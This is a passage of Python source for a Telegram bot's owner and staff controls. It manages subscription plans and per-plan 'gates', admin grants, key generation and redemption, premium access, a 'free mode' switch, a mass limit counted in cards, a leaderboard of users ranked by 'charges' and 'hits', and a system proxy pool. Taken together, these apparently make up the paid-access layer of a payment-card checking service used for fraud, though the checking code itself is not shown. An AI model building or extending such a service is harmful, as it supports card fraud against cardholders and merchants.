        f'<b>𝗡𝗮𝗺𝗲</b>{TAB}{html.escape(p["name"])}\n'
        f'{ui_kv("𝗗𝗮𝘆𝘀", p["days"])}\n'
        f'<b>𝗣𝗿𝗶𝗰𝗲</b>{TAB}<code>{html.escape(str(p["price"]))}</code>\n'
        f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", p["workers"])}'
    )

def _plan_gates_text(pk: str) -> str | None:
    p = get_plan(pk)
    if not p:
        return None
    gates = p.get("gates") or {}
    lines = []
    for g, label in _GATES.items():
        state = f"{E_OK} 𝗢𝗻" if gates.get(g, True) else f"{E_FAIL} 𝗢𝗳𝗳"
        lines.append(f"<b>{label}</b>{TAB}{state}")
    return (
        f'{ui_head("𝗣𝗟𝗔𝗡 𝗚𝗔𝗧𝗘𝗦", E_CAPTCHA)}\n\n'
        f'<b>𝗞𝗲𝘆</b>{TAB}<code>{html.escape(pk)}</code>\n'
        f'<b>𝗡𝗮𝗺𝗲</b>{TAB}{html.escape(p["name"])}\n\n'
        + "\n".join(lines)
        + f'\n\n{ui_note("Tap a gate to toggle it")}'
    )

def _plan_gates_markup(pk: str) -> dict:
    p = get_plan(pk) or {}
    gates = p.get("gates") or {}
    rows = []
    for g, label in _GATES.items():
        on = gates.get(g, True)
        rows.append([{
            "text": label,
            "callback_data": f"{PE}t:{pk}:{g}",
            "icon_custom_emoji_id": "5260726538302660868" if on else "5260342697075416641",
            "style": "success" if on else "danger",
        }])
    rows.append([
        {"text": "𝗕𝗮𝗰𝗸", "callback_data": f"{PE}e:{pk}",
         "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
    ])
    return {"inline_keyboard": rows}

async def callback_planedit(call: types.CallbackQuery, state: FSMContext):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return

    data = call.data or ""
    rest = data[len(PE):]
    parts = rest.split(":", 2)
    sub = parts[0] if parts else ""

    # ── Plans list ────────────────────────────────────────────────────────
    if sub == "main":
        await state.finish()
        await call.message.edit_text(
            _plans_list_text(), parse_mode="HTML", reply_markup=_plans_list_markup())
        await call.answer()
        return

    # ── View / edit single plan ───────────────────────────────────────────
    if sub == "e" and len(parts) >= 2:
        pk = parts[1]
        text = _plan_detail_text(pk)
        if not text:
            await call.answer("Plan not found", show_alert=True)
            return
        await state.finish()
        await call.message.edit_text(
            text, parse_mode="HTML", reply_markup=_plan_edit_markup(pk))
        await call.answer()
        return

    # ── Plan gates view ───────────────────────────────────────────────────
    if sub == "g" and len(parts) >= 2:
        pk = parts[1]
        text = _plan_gates_text(pk)
        if not text:
            await call.answer("Plan not found", show_alert=True)
            return
        await state.finish()
        await call.message.edit_text(
            text, parse_mode="HTML", reply_markup=_plan_gates_markup(pk))
        await call.answer()
        return

    # ── Toggle a plan gate ────────────────────────────────────────────────
    if sub == "t" and len(parts) >= 3:
        pk = parts[1]
        gate = parts[2]
        if gate not in _GATES:
            await call.answer("Unknown gate", show_alert=True)
            return
        p = get_plan(pk)
        if not p:
            await call.answer("Plan not found", show_alert=True)
            return
        new_state = not (p.get("gates") or {}).get(gate, True)
        await asyncio.to_thread(set_plan_gate, pk, gate, new_state)
        await call.answer(f"{'On' if new_state else 'Off'}")
        text = _plan_gates_text(pk)
        if text:
            await call.message.edit_text(
                text, parse_mode="HTML", reply_markup=_plan_gates_markup(pk))
        return

    # ── Edit a plan field ─────────────────────────────────────────────────
    if sub == "f" and len(parts) >= 3:
        pk = parts[1]
        field = parts[2]
        if field not in _PLAN_FIELDS:
            await call.answer()
            return
        p = get_plan(pk)
        if not p:
            await call.answer("Plan not found", show_alert=True)
            return
        label = _PLAN_FIELD_LABELS[field]
        current = p.get(field, "—")
        prompt = f'Send the new <b>{label}</b> value'
        await state.set_state(PlanEditStates.waiting_field_value)
        await state.update_data(pe_target="plan_field", pe_pk=pk, pe_field=field)
        await call.message.edit_text(
            f'{ui_head("𝗘𝗗𝗜𝗧 𝗣𝗟𝗔𝗡", E_BOLT)}\n\n'
            f'<b>𝗞𝗲𝘆</b>{TAB}<code>{html.escape(pk)}</code>\n\n'
            f'{prompt}\n'
            f'<b>𝗖𝘂𝗿𝗿𝗲𝗻𝘁</b>{TAB}<code>{html.escape(str(current))}</code>',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "𝗕𝗮𝗰𝗸", "callback_data": f"{PE}e:{pk}",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Add new plan ──────────────────────────────────────────────────────
    if sub == "add":
        await state.set_state(PlanEditStates.waiting_add_line)
        await call.message.edit_text(
            f'{ui_head("𝗡𝗘𝗪 𝗣𝗟𝗔𝗡", E_STAR)}\n\n'
            f'Send plan details separated by <code>|</code>:\n'
            f'<code>key|name|days|workers|price</code>\n\n'
            f'{ui_note("Ex: <code>4|Trial|1|1|$2</code>")}',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "𝗖𝗮𝗻𝗰𝗲𝗹", "callback_data": f"{PE}main",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Delete plan — confirmation ────────────────────────────────────────
    if sub == "d" and len(parts) >= 2:
        pk = parts[1]
        p = get_plan(pk)
        if not p:
            await call.answer("Plan not found", show_alert=True)
            return
        await state.finish()
        await call.message.edit_text(
            f'{ui_head("𝗥𝗘𝗠𝗢𝗩𝗘 𝗣𝗟𝗔𝗡", E_FAIL)}\n\n'
            f'<code>{html.escape(pk)}</code>{TAB}{html.escape(p["name"])}\n'
            f'<code>{p["days"]}d</code>',
            parse_mode="HTML",
            reply_markup={"inline_keyboard": [[
                {"text": "𝗬𝗲𝘀, 𝗿𝗲𝗺𝗼𝘃𝗲", "callback_data": f"{PE}y:{pk}",
                 "icon_custom_emoji_id": "5260342697075416641", "style": "danger"},
                {"text": "𝗡𝗼", "callback_data": f"{PE}e:{pk}",
                 "icon_custom_emoji_id": "5445408306669582934", "style": "success"},
            ]]},
        )
        await call.answer()
        return

    # ── Delete plan — confirmed ───────────────────────────────────────────
    if sub == "y" and len(parts) >= 2:
        pk = parts[1]
        p = get_plan(pk)
        if not p:
            await call.answer("Plan not found", show_alert=True)
            return
        await asyncio.to_thread(delete_plan, pk)
        await call.answer("Removed")
        await call.message.edit_text(
            _plans_list_text(), parse_mode="HTML", reply_markup=_plans_list_markup())
        return

    await call.answer()

async def planedit_field_handler(message: types.Message, state: FSMContext):
    if not _is_owner(message.from_user.id):
        await state.finish()
        return
    text = (message.text or "").strip()
    if text.lower() == "/cancel":
        await state.finish()
        await message.reply(f"{E_BOLT} <b>𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱</b>", parse_mode="HTML")
        return

    fsm = await state.get_data()
    target = fsm.get("pe_target", "")

    if target == "plan_field":
        pk = fsm.get("pe_pk", "")
        field = fsm.get("pe_field", "")
        p = get_plan(pk)
        if not p or field not in _PLAN_FIELDS:
            await state.finish()
            return
        if field in ("days", "workers"):
            if not text.isdigit():
                await message.reply(
                    f"{E_FAIL} <b>𝗜𝗻𝘃𝗮𝗹𝗶𝗱 𝘃𝗮𝗹𝘂𝗲</b>\n{ui_note('Send a whole number')}",
                    parse_mode="HTML",
                )
                return
            val = int(text)
        else:
            val = text
        p[field] = val
        await asyncio.to_thread(save_plan, pk, p)
        await state.finish()
        label = _PLAN_FIELD_LABELS[field]
        await message.reply(
            f'{ui_head("𝗣𝗟𝗔𝗡 𝗨𝗣𝗗𝗔𝗧𝗘𝗗", E_OK)}\n\n'
            f'<b>𝗞𝗲𝘆</b>{TAB}<code>{html.escape(pk)}</code>\n'
            f'<b>{label}</b>{TAB}<code>{html.escape(str(val))}</code>',
            parse_mode="HTML",
        )
        return

    await state.finish()

async def planedit_add_handler(message: types.Message, state: FSMContext):
    if not _is_owner(message.from_user.id):
        await state.finish()
        return
    text = (message.text or "").strip()
    if text.lower() == "/cancel":
        await state.finish()
        await message.reply(f"{E_BOLT} <b>𝗖𝗮𝗻𝗰𝗲𝗹𝗹𝗲𝗱</b>", parse_mode="HTML")
        return
    parts = [p.strip() for p in text.split("|")]
    if len(parts) != 5:
        await message.reply(
            f'{ui_head("𝗡𝗘𝗪 𝗣𝗟𝗔𝗡", E_FAIL)}\n\n'
            f'Send <code>key|name|days|workers|price</code>\n\n'
            f'{ui_note("Ex: <code>4|Trial|1|1|$2</code>")}',
            parse_mode="HTML",
        )
        return
    pk, name, days_s, workers_s, price = parts
    if not pk or not name:
        await message.reply(
            f'{ui_head("𝗡𝗘𝗪 𝗣𝗟𝗔𝗡", E_FAIL)}\n\n'
            f'{ui_note("Key and name cannot be empty")}',
            parse_mode="HTML",
        )
        return
    if not days_s.isdigit() or not workers_s.isdigit():
        await message.reply(
            f'{ui_head("𝗡𝗘𝗪 𝗣𝗟𝗔𝗡", E_FAIL)}\n\n'
            f'{ui_note("Days and workers must be numbers")}',
            parse_mode="HTML",
        )
        return
    plan = {"name": name, "days": int(days_s), "workers": int(workers_s), "price": price}
    await asyncio.to_thread(save_plan, pk, plan)
    await state.finish()
    await message.reply(
        f'{ui_head("𝗣𝗟𝗔𝗡 𝗔𝗗𝗗𝗘𝗗", E_OK)}\n\n'
        f'<b>𝗞𝗲𝘆</b>{TAB}<code>{html.escape(pk)}</code>\n'
        f'<b>𝗡𝗮𝗺𝗲</b>{TAB}{html.escape(name)}\n'
        f'{ui_kv("𝗗𝗮𝘆𝘀", days_s)}\n'
        f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", workers_s)}\n'
        f'<b>𝗣𝗿𝗶𝗰𝗲</b>{TAB}<code>{html.escape(price)}</code>',
        parse_mode="HTML",
    )

# ── Owner Commands ────────────────────────────────────────────────────────────

# Key uses are unlimited: /gkey [uses] accepts any positive number of redems.

# Admins get the top plan as well as the staff bypass, so their /sh, /msh and
# worker count match a paying Premium user.
_ADMIN_PLAN_KEY = "3"

async def add_adm_handler(message: types.Message):
    """`/add_adm [uid]` grants admin access, `/rm_adm [uid]` revokes it."""
    if not _is_owner(message.from_user.id):
        return
    args = (message.text or "").split()
    removing = (args[0] if args else "").lstrip("/").split("@")[0].lower() == "rm_adm"
    ids = await asyncio.to_thread(_get_admins)
    if len(args) < 2 or not args[1].isdigit():
        admin_lines = "\n".join(ui_kv("𝗜𝗗", i) for i in ids) or ui_note("No admins yet")
        await message.reply(
            f'{ui_head("𝗔𝗗𝗠𝗜𝗡𝗦", E_USER)}\n\n'
            f'{ui_cmd("/add_adm [uid]", "grant admin")}\n'
            f'{ui_cmd("/rm_adm [uid]", "revoke admin")}\n\n'
            f'{ui_section("𝗖𝘂𝗿𝗿𝗲𝗻𝘁", E_STAR)}\n'
            f'{admin_lines}',
            parse_mode="HTML",
        )
        return
    uid = int(args[1])
    if _is_owner(uid):
        owner_note = ui_note("That is the owner \u2014 already full access")
        await message.reply(
            f'{ui_head("𝗔𝗗𝗠𝗜𝗡𝗦", E_FAIL)}\n\n'
            f'{owner_note}',
            parse_mode="HTML",
        )
        return

    plan_line = ""
    if removing:
        if uid not in ids:
            note = "Not an admin"
        else:
            ids.remove(uid)
            await asyncio.to_thread(_set_admins, ids)
            note = "Admin removed"
            try:
                await message.bot.send_message(
                    uid,
                    f'{ui_head("𝗔𝗗𝗠𝗜𝗡 𝗔𝗖𝗖𝗘𝗦𝗦", E_FAIL)}\n\n'
                    f'{ui_note("Your admin access was removed")}',
                    parse_mode="HTML",
                )
            except Exception:
                pass
    elif uid in ids:
        note = "Already an admin"
    else:
        ids.append(uid)
        await asyncio.to_thread(_set_admins, ids)
        note = "Admin added"
        # Same grant as /addp, so an admin also reads as a Premium user.
        from datetime import datetime, timezone, timedelta
        plan = await asyncio.to_thread(get_plan, _ADMIN_PLAN_KEY)
        if plan:
            expiry = datetime.now(tz=timezone.utc) + timedelta(days=plan["days"])
            await asyncio.to_thread(
                save_premium, uid,
                premium_payload_from_plan(plan, expiry.timestamp(), plan_key=_ADMIN_PLAN_KEY),
            )
            plan_line = (
                f'{ui_kv("𝗣𝗹𝗮𝗻", html.escape(str(plan["name"])))}\n'
                f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry.strftime("%Y-%m-%d %H:%M UTC"))}\n'
            )
        else:
            note = f"Admin added \u2014 plan {_ADMIN_PLAN_KEY} is missing, no plan granted"
        try:
            await message.bot.send_message(
                uid,
                f'{ui_head("𝗔𝗗𝗠𝗜𝗡 𝗔𝗖𝗖𝗘𝗦𝗦", E_CROWN)}\n\n'
                f'{ui_note("You are now an admin")}\n'
                f'{plan_line}'
                f'\n{ui_cmd("/start", "open the Admin panel")}',
                parse_mode="HTML",
            )
        except Exception:
            pass

    await message.reply(
        f'{ui_head("𝗔𝗗𝗠𝗜𝗡𝗦", E_OK)}\n\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿", uid)}\n'
        f'{plan_line}'
        f'{ui_note(note)}',
        parse_mode="HTML",
    )

async def free_handler(message: types.Message):
    """`/free on|off` — owner-only. On: every gate/tool skips the plan check
    for all users (no redeem key needed). Off: plans are enforced again."""
    if not _is_owner(message.from_user.id):
        return
    args = (message.text or "").split()
    arg = args[1].lower() if len(args) > 1 else ""
    if arg not in ("on", "off"):
        on = await asyncio.to_thread(_free_mode)
        state = f"𝗢𝗡  {E_LIGHTNING}" if on else f"𝗢𝗙𝗙  {E_DOT_OFF}"
        await message.reply(
            f'{ui_head("𝗙𝗥𝗘𝗘 𝗠𝗢𝗗𝗘", E_DIAMOND)}\n\n'
            f'{ui_kv("𝗦𝘁𝗮𝘁𝘂𝘀", state)}\n\n'
            f'{ui_cmd("/free on", "no plan needed for anyone")}\n'
            f'{ui_cmd("/free off", "enforce plans again")}',
            parse_mode="HTML",
        )
        return
    await asyncio.to_thread(db_set_setting, "free_mode", "1" if arg == "on" else "0")
    if arg == "on":
        await message.reply(
            f'{ui_head("𝗙𝗥𝗘𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡", E_LIGHTNING)}\n\n'
            f'{ui_note("Every gate and tool is now open to everyone — no plan needed")}\n'
            f'{ui_kv("Max concurrency", _FREE_MODE_MAX_WORKERS)}',
            parse_mode="HTML",
        )
    else:
        await message.reply(
            f'{ui_head("𝗙𝗥𝗘𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙", E_DOT_OFF)}\n\n'
            f'{ui_note("Plans are enforced again")}',
            parse_mode="HTML",
        )

async def gkey_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    args = message.text.split() if message.text else []
    if len(args) < 3:
        plans = await asyncio.to_thread(get_all_plans)
        plan_lines = "\n".join(
            f"<code>{pk}</code>{TAB}{html.escape(p['name'])}"
            for pk, p in plans.items()
        )
        await message.reply(
            f'{ui_head("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗞𝗘𝗬𝗦", E_BOLT)}\n\n'
            f'{ui_cmd("/gkey [uses] [plan]", "one key, [uses] redeems")}\n\n'
            f'{ui_section("𝗣𝗹𝗮𝗻𝘀", E_STAR)}\n'
            f'{plan_lines}\n\n'
            f'<b>𝗞𝗲𝘆 𝗳𝗼𝗿𝗺𝗮𝘁</b>{TAB}<code>{html.escape(KEY_PREFIX)}xxxx-xxxx</code>',
            parse_mode="HTML",
        )
        return
    if not args[1].isdigit():
        await message.reply(
            f'{ui_head("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗞𝗘𝗬𝗦", E_FAIL)}\n\n'
            f'{ui_note("Uses must be a number")}',
            parse_mode="HTML",
        )
        return
    n = int(args[1])
    if n < 1:
        await message.reply(
            f'{ui_head("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗞𝗘𝗬𝗦", E_FAIL)}\n\n'
            f'{ui_note("Uses must be at least 1")}',
            parse_mode="HTML",
        )
        return
    plan_key = args[2].strip()
    plans = await asyncio.to_thread(get_all_plans)
    if plan_key not in plans:
        plan_list = "\n".join(f"<code>{k}</code>{TAB}{html.escape(p['name'])}" for k, p in plans.items())
        await message.reply(
            f'{ui_head("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗞𝗘𝗬𝗦", E_FAIL)}\n\n'
            f'{ui_section("𝗔𝘃𝗮𝗶𝗹𝗮𝗯𝗹𝗲 𝗽𝗹𝗮𝗻𝘀")}\n'
            f'{plan_list}',
            parse_mode="HTML",
        )
        return
    plan = plans[plan_key]
    try:
        key = await asyncio.to_thread(generate_key, n, plan_key, plan["name"])
    except Exception:
        await message.reply(
            f'{ui_head("𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘 𝗞𝗘𝗬𝗦", E_FAIL)}\n\n'
            f'{ui_note("Failed to generate the key")}',
            parse_mode="HTML",
        )
        return
    pname = plan["name"]
    pdays = plan["days"]
    dur = f"1 day" if pdays == 1 else f"{pdays} days"
    key_line = f"<code>{html.escape(key)}</code>"
    await message.reply(
        f'{ui_head("𝗚𝗲𝗻𝗲𝗿𝗮𝘁𝗲𝗱 𝗸𝗲𝘆𝘀", E_OK)}\n\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻", pname)}\n'
        f'{ui_kv("𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻", dur)}\n'
        f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", plan["workers"])}\n'
        f'{ui_kv("𝗞𝗲𝘆𝘀", 1)}\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿𝘀", n)}\n\n'
        f'{ui_section("𝗖𝗼𝗱𝗲𝘀", E_CODES)}\n'
        f'{key_line}\n\n'
        f'<blockquote>/redeem CODE {E_REDEEM_OK}</blockquote>',
        parse_mode="HTML",
    )

async def redeem_handler(message: types.Message):
    args = message.text.split(maxsplit=1) if message.text else []
    if len(args) < 2 or not args[1].strip():
        await message.reply(
            f'{ui_head("𝗥𝗲𝗱𝗲𝗲𝗺", E_BOLT)}\n\n'
            f'<code>/redeem {html.escape(KEY_PREFIX)}xxxx-xxxx</code>',
            parse_mode="HTML",
        )
        return
    uid = message.from_user.id
    pdata = await asyncio.to_thread(get_premium, uid)
    if pdata and pdata.get("expiry", 0) > time.time():
        await message.reply(
            f'<b>𝗥𝗲𝗱𝗲𝗲𝗺 𝗲𝗿𝗿𝗼𝗿</b>{E_FAIL}\n{SEP}\n\n'
            f'<b>You already have an active plan</b>',
            parse_mode="HTML",
        )
        return
    key_text = args[1].strip()
    ok, code, extra = await asyncio.to_thread(redeem_key, uid, key_text)
    if ok and extra:
        plan = extra["plan"]
        expiry = extra["expiry"]
        expiry_str = expiry.strftime("%Y-%m-%d %H:%M UTC")
        dur = f"1 day" if plan['days'] == 1 else f"{plan['days']} days"
        await message.reply(
            f'{ui_head("𝗣𝗹𝗮𝗻 𝗔𝗰𝘁𝗶𝘃𝗮𝘁𝗲𝗱", E_PLAN_OK)}\n\n'
            f'{ui_kv("𝗣𝗹𝗮𝗻", plan["name"])}\n'
            f'{ui_kv("𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻", dur)}\n'
            f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", plan["workers"])}\n'
            f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry_str)}',
            parse_mode="HTML",
        )
        return
    error_msgs = {
        "not_found": "Invalid or unknown key",
        "used": "This key has no redeems left",
        "already": "You have already redeemed this key",
        "bad_plan": "Key plan is corrupt — contact admin",
    }
    err_text = error_msgs.get(code, "Redeem failed — try again later")
    if code == "invalid_format":
        await message.reply(
            f'{ui_head("𝗥𝗲𝗱𝗲𝗲𝗺", E_REDEEM)}\n\n'
            f'<b>Invalid key</b> {E_BLOCK}',
            parse_mode="HTML",
        )
        return
    await message.reply(
        f'<b>𝗥𝗲𝗱𝗲𝗲𝗺 𝗲𝗿𝗿𝗼𝗿</b>{E_FAIL}\n{SEP}\n\n'
        f'<b>{err_text}</b>',
        parse_mode="HTML",
    )

async def top_handler(message: types.Message):
    args = message.text.split() if message.text else []
    period_str = args[1].strip().lower() if len(args) > 1 else "1d"
    if period_str not in ("1d", "15d", "30d"):
        await message.reply(
            f'{ui_head("𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱", E_WARN)}\n\n'
            f'{ui_cmd("/top 1d", "last 24 hours")}\n'
            f'{ui_cmd("/top 15d", "last 15 days")}\n'
            f'{ui_cmd("/top 30d", "last 30 days")}',
            parse_mode="HTML",
        )
        return
    days = int(period_str.replace("d", ""))
    rows = await asyncio.to_thread(get_top_chargers, days)
    if not rows:
        await message.reply(
            f'{ui_head("𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱", E_STAR)}\n\n'
            f'{ui_kv("𝗣𝗲𝗿𝗶𝗼𝗱", period_str)}\n\n'
            f'{ui_note("No charges found in this period")}',
            parse_mode="HTML",
        )
        return
    lines = []
    for row in rows[:5]:
        uname = str(row.get("username") or "")
        fname = html.escape(str(row.get("first_name") or "User"))
        row_uid = int(row.get("user_id") or 0)
        # First name is the visible label; the username (or profile) is the link.
        if uname:
            who = f'<a href="https://t.me/{html.escape(uname)}">{fname}</a>'
        else:
            who = f'<a href="tg://user?id={row_uid}">{fname}</a>'
        lines.append(f'{E_MEDAL}{who} : <code>{row["hits"]}</code>')
    board = "\n".join(lines)
    await message.reply(
        f'{ui_head("𝗟𝗲𝗮𝗱𝗲𝗿𝗯𝗼𝗮𝗿𝗱", E_STAR)}\n\n'
        f'{ui_kv("𝗣𝗲𝗿𝗶𝗼𝗱", period_str)}\n\n'
        f'{board}',
        parse_mode="HTML",
    )

async def bal_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    args = message.text.split() if message.text else []
    if len(args) < 2:
        await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗨𝗦𝗘𝗥", E_WARN)}\n\n'
            f'{ui_cmd("/bal [userid]", "check a user plan")}',
            parse_mode="HTML",
        )
        return
    try:
        target_uid = int(args[1])
    except ValueError:
        await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗨𝗦𝗘𝗥", E_FAIL)}\n\n'
            f'{ui_note("Invalid user ID")}',
            parse_mode="HTML",
        )
        return
    pdata = await asyncio.to_thread(get_premium, target_uid)
    if not pdata:
        await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗨𝗦𝗘𝗥", E_WARN)}\n\n'
            f'{ui_kv("𝗨𝘀𝗲𝗿", target_uid)}\n'
            f'{ui_note("No active plan")}',
            parse_mode="HTML",
        )
        return
    from datetime import datetime, timezone
    exp = pdata.get("expiry", 0)
    expired = exp <= time.time()
    expiry_str = datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d") if exp else "—"
    await message.reply(
        f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗨𝗦𝗘𝗥", E_OK)}\n\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿", target_uid)}\n'
        f'<b>𝗣𝗹𝗮𝗻</b>{TAB}<code>{html.escape(str(pdata.get("plan", "—")))}</code>\n'
        f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", pdata.get("workers", 0))}\n'
        f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry_str)}\n'
        f'{ui_kv("𝗦𝘁𝗮𝘁𝘂𝘀", "EXPIRED" if expired else "ACTIVE")}',
        parse_mode="HTML",
    )

async def set_lmt_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return
    args = message.text.split() if message.text else []
    current = await asyncio.to_thread(_get_mass_limit)
    if len(args) < 2:
        await message.reply(
            f'{ui_head("𝗠𝗔𝗦𝗦 𝗟𝗜𝗠𝗜𝗧", E_BOLT)}\n\n'
            f'{ui_kv("𝗖𝘂𝗿𝗿𝗲𝗻𝘁", current)}\n'
            f'{ui_cmd("/set_lmt [limit]", "set mass limit")}',
            parse_mode="HTML",
        )
        return
    try:
        new_limit = int(args[1])
    except ValueError:
        await message.reply(
            f'{ui_head("𝗠𝗔𝗦𝗦 𝗟𝗜𝗠𝗜𝗧", E_FAIL)}\n\n'
            f'{ui_note("Limit must be a number")}',
            parse_mode="HTML",
        )
        return
    if new_limit < 1:
        await message.reply(
            f'{ui_head("𝗠𝗔𝗦𝗦 𝗟𝗜𝗠𝗜𝗧", E_FAIL)}\n\n'
            f'{ui_note("Limit must be at least 1")}',
            parse_mode="HTML",
        )
        return
    await asyncio.to_thread(db_set_setting, "mass_limit", str(new_limit))
    await message.reply(
        f'{ui_head("𝗠𝗔𝗦𝗦 𝗟𝗜𝗠𝗜𝗧 𝗨𝗣𝗗𝗔𝗧𝗘𝗗", E_OK)}\n\n'
        f'{ui_kv("𝗟𝗶𝗺𝗶𝘁", f"{new_limit} cards")}',
        parse_mode="HTML",
    )

async def addp_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    args = message.text.split() if message.text else []
    if len(args) < 3:
        plans = await asyncio.to_thread(get_all_plans)
        plan_lines = "\n".join(
            f"<code>{k}</code>{TAB}{html.escape(p['name'])}\n"
            f"{TAB}<code>{p['days']}d</code> · <code>{p['workers']}w</code> · "
            f"<code>{html.escape(str(p['price']))}</code>"
            for k, p in plans.items()
        ) or "No plans yet"
        await message.reply(
            f'{ui_head("𝗔𝗱𝗱 𝗣𝗿𝗲𝗺𝗶𝘂𝗺", E_BOLT)}\n\n'
            f'{ui_cmd("/addp [plan] [userid]", "grant a plan")}\n\n'
            f'{ui_section("𝗣𝗹𝗮𝗻𝘀", E_SPARKLE)}\n'
            f'{plan_lines}',
            parse_mode="HTML",
        )
        return

    plan_key = args[1].strip().lower()
    plan = await asyncio.to_thread(get_plan, plan_key)
    if not plan:
        await message.reply(
            f'{ui_head("𝗔𝗱𝗱 𝗣𝗿𝗲𝗺𝗶𝘂𝗺", E_FAIL)}\n\n'
            f'{ui_kv("𝗣𝗹𝗮𝗻", plan_key)}\n'
            f'<b>Unknown plan</b>',
            parse_mode="HTML",
        )
        return

    if not args[2].isdigit():
        await message.reply(
            f'{ui_head("𝗔𝗱𝗱 𝗣𝗿𝗲𝗺𝗶𝘂𝗺", E_FAIL)}\n\n'
            f'<b>User ID must be a number</b>',
            parse_mode="HTML",
        )
        return

    user_id = int(args[2])
    from datetime import datetime, timezone, timedelta
    expiry = datetime.now(tz=timezone.utc) + timedelta(days=plan["days"])
    payload = premium_payload_from_plan(plan, expiry.timestamp(), plan_key=plan_key)
    await asyncio.to_thread(save_premium, user_id, payload)
    expiry_str = expiry.strftime("%Y-%m-%d %H:%M:%S")

    await message.reply(
        f'{ui_head("𝗣𝗹𝗮𝗻 𝗔𝗱𝗱𝗲𝗱", E_PLAN_OK)}\n\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿", user_id)}\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻", plan["name"])}\n'
        f'{ui_kv("𝗗𝗮𝘆𝘀", plan["days"])}\n'
        f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", plan["workers"])}\n'
        f'{ui_kv("𝗣𝗿𝗶𝗰𝗲", plan["price"])}\n'
        f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry_str)}',
        parse_mode="HTML",
    )

    try:
        addp_dur = f"1 day" if plan['days'] == 1 else f"{plan['days']} days"
        await message.bot.send_message(
            user_id,
            f'{ui_head("𝗣𝗹𝗮𝗻 𝗔𝗰𝘁𝗶𝘃𝗮𝘁𝗲𝗱", E_PLAN_OK)}\n\n'
            f'{ui_kv("𝗣𝗹𝗮𝗻", plan["name"])}\n'
            f'{ui_kv("𝗗𝘂𝗿𝗮𝘁𝗶𝗼𝗻", addp_dur)}\n'
            f'{ui_kv("𝗪𝗼𝗿𝗸𝗲𝗿𝘀", plan["workers"])}\n'
            f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝘆", expiry_str)}',
            parse_mode="HTML",
        )
    except Exception:
        pass

async def rmp_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    args = message.text.split() if message.text else []
    if len(args) < 2 or not args[1].isdigit():
        await message.reply(
            f'{ui_head("𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗲𝗺𝗶𝘂𝗺", E_BOLT)}\n\n'
            f'{ui_cmd("/rmp [userid]", "remove a user plan")}',
            parse_mode="HTML",
        )
        return

    user_id = int(args[1])
    pdata = await asyncio.to_thread(get_premium, user_id)
    if not pdata:
        await message.reply(
            f'{ui_head("𝗥𝗲𝗺𝗼𝘃𝗲 𝗣𝗿𝗲𝗺𝗶𝘂𝗺", E_WARN)}\n\n'
            f'{ui_kv("𝗨𝘀𝗲𝗿", user_id)}\n'
            f'<b>This user has no premium</b>',
            parse_mode="HTML",
        )
        return

    await asyncio.to_thread(delete_premium, user_id)
    await message.reply(
        f'{ui_head("𝗣𝗹𝗮𝗻 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", E_OK)}\n\n'
        f'{ui_kv("𝗨𝘀𝗲𝗿", user_id)}',
        parse_mode="HTML",
    )

    try:
        await message.bot.send_message(
            user_id,
            f'{ui_head("𝗣𝗹𝗮𝗻 𝗥𝗲𝗺𝗼𝘃𝗲𝗱", E_WARN)}\n\n'
            f'<b>Your premium access has been removed</b>',
            parse_mode="HTML",
        )
    except Exception:
        pass

async def _sys_proxy_add_bulk(message: types.Message, raw_text: str):
    current = await asyncio.to_thread(_get_system_proxies)
    proxy_list = _parse_proxy_lines(raw_text)
    if not proxy_list:
        await message.reply(
            f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_FAIL)}\n\n'
